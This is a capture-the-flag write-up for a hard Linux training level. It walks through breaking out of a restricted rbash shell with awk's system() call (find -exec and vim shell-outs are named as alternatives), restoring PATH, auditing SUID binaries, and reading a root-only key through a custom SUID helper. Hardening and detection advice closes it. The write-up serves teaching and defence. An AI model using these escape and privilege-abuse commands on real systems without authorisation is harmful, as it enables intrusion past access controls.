# Linux Hard — Level 42: Restricted Shell Jailbreak

- **Platform:** RedTeamXperience (CICSA V4.INE LITE course)
- **Module:** Part 1: Threats and Vulnerability Management
- **Difficulty / Points:** **Hard** / 200 pts
- **Date solved:** 2026-12-10
- **Flag:** `CTF{REDACTED}` (flag redacted; copy from the terminal, watch look-alike chars)

## Objective
Escape a restricted shell (`rbash`) that whitelists only a few commands and locks the environment, restore a full `PATH`, audit the system for SUID binaries, and run the custom SUID "reader" to extract the root-only `/var/vault/jail_master_key.txt`.

## Key concepts (glossary)
- **restricted shell** (`rbash` = `bash -r`) (blocks `cd`, changing `PATH`/`SHELL`/`ENV`, command names containing `/`, and output redirection `>` — confines you to whitelisted commands).
- **jailbreak / escape** (using an *allowed* program to spawn an unrestricted shell — the **GTFOBins** idea).
- **`PATH`** (env var of command directories; the jail sets it to one tiny dir so only whitelisted commands resolve; restore it to the real system dirs after escaping).
- **SUID** (set-user-ID bit — a binary runs as its owner (root), so it can read root-only files; `find / -perm -4000` lists them). (Same mechanism as Levels 27/33.)
- **elevated reader** (the custom SUID-root binary `/opt/jail_reader` that reads the protected key file as root).

## Phased approach
```
Phase 1  recon    → echo $0/$PATH = rbash, PATH=/home/student/bin; ls bin whitelist = awk,find,vi,vim,ls,date
Phase 2  escape   → awk 'BEGIN{system("/bin/bash")}' → 0=/bin/bash, cd / works = escaped
Phase 3  restore  → export PATH=/usr/bin:/bin:/usr/sbin:/sbin:/usr/local/bin ; read README
Phase 4  SUID     → find / -perm -4000 -type f → /opt/jail_reader (custom, SUID root) among standard ones
Phase 5  extract  → /opt/jail_reader /var/vault/jail_master_key.txt → CTF{REDACTED} 🎯
```

## Trail
```
echo $0 ; echo $PATH ──▶ SHELL=/bin/rbash, PATH=/home/student/bin (locked)
   │
ls -la bin ──▶ whitelist symlinks: awk→gawk, find, vi, vim, ls, date  (4 are GTFOBins escapes)
   │   (cat, sort = command not found → very tight jail)
   ▼
awk 'BEGIN{system("/bin/bash")}' ──▶ gawk execs /bin/bash directly ──▶ 0=/bin/bash ; cd / works = ESCAPED
   │
export PATH=/usr/bin:/bin:/usr/sbin:/sbin:/usr/local/bin ──▶ full toolset restored ; cat README ok
   │
find / -perm -4000 -type f ──▶ /opt/jail_reader (-rwsr-xr-x root) ; rest standard (sudo,su,passwd,mount…)
   │   /var/vault/jail_master_key.txt = -rw------- root (unreadable as student)
   ▼
/opt/jail_reader /var/vault/jail_master_key.txt ──▶ CTF{REDACTED} 🎯
```

## Commands and their purpose

| # | Phase | Command | Purpose |
|---|---|---|---|
| 1 | 1 | `echo "0=$0 SHELL=$SHELL"; echo "PATH=$PATH"` | Confirm rbash + locked PATH (`/home/student/bin`) |
| 2 | 1 | `ls -la bin` | The whitelist = symlinks: awk, find, vi, vim, ls, date |
| 3 | 1 | `compgen -c` | Full callable list (builtins + whitelist) — scan for an escape tool |
| 4 | 2 | `awk 'BEGIN{system("/bin/bash")}'` | gawk's `system()` execs `/bin/bash` directly → unrestricted shell (bypasses rbash) |
| 5 | 2 | `echo "0=$0"; cd /; pwd` | Verify escape — `cd` now works, `$0=/bin/bash` |
| 6 | 3 | `export PATH=/usr/bin:/bin:/usr/sbin:/sbin:/usr/local/bin` | Restore the full system PATH |
| 7 | 4 | `find / -perm -4000 -type f 2>/dev/null` | SUID audit → the custom `/opt/jail_reader` |
| 8 | 4 | `ls -la /opt/jail_reader; ls -la /var/vault/` | Confirm SUID-root reader + the `-rw-------` root target |
| 9 | 5 | `/opt/jail_reader /var/vault/jail_master_key.txt` | Reader runs as root → prints the master key (the flag) |

### Why `awk` breaks rbash
rbash only polices commands typed at *its* prompt (no `/` in command names, no `cd`, locked env). But `awk 'BEGIN{system("/bin/bash")}'` makes **awk itself** exec `/bin/bash` via the C `system()` call — the restricted shell never evaluates it. The launched `/bin/bash` has no `-r`, so all restrictions are gone. `find . -exec /bin/bash \;` and `vim`→`:!/bin/bash` achieve the same.

## Mistakes / traps avoided
- **rbash while enumerating:** can't `cat` (not whitelisted), can't `cd`, can't use `/` in a command name. Read files with a whitelisted tool (`vi README.txt`) until you escape; `/` is only allowed inside *arguments* (`ls /var/vault`).
- **Escaped shell still has the tiny PATH:** the new `/bin/bash` inherited `PATH=/home/student/bin`, so `cat`/`find` failed until `export PATH=...`. Restore PATH right after escaping.
- **Picking the SUID target:** ignore the standard SUID set (`sudo`, `su`, `passwd`, `mount`, `chfn`, `chsh`, `gpasswd`, `newgrp`, `umount`, dbus/ssh helpers) — the custom `/opt/jail_reader` is the intended one.
- **Look-alikes:** capital `L` in `MMqL4`; `g` vs `q` both present.

## Takeaways
- **Why it works:** a command whitelist is only as strong as its most capable member — `awk`/`vim`/`find` can each spawn a shell, so whitelisting any of them defeats the jail. Then an over-privileged SUID helper hands out root reads.
- **Security angle (blue/hardening):**
  - **Prevention:** build restricted-shell whitelists from tools that **cannot** shell out (no interpreters, editors, pagers, `find`, `awk`); set `PATH` read-only to a dir the user can't write; prefer purpose-built jails (`lshell`, containers, `ForceCommand`) over rbash. Audit SUID binaries and remove/replace custom "reader" helpers with least-privilege designs (drop privileges, validate the exact path, no arbitrary file argument).
  - **Detection:** alert on a shell whose parent is `awk`/`vim`/`find`/`man` (shell-escape signature), on `PATH` being rewritten right after an interactive login, and on executions of custom SUID binaries.
  - MITRE: **T1548.001** (Setuid/Setgid abuse — the reader) + restricted-shell escape via **T1059** (Command/Scripting Interpreter) / GTFOBins; **T1083** (File/Directory Discovery — the SUID audit).
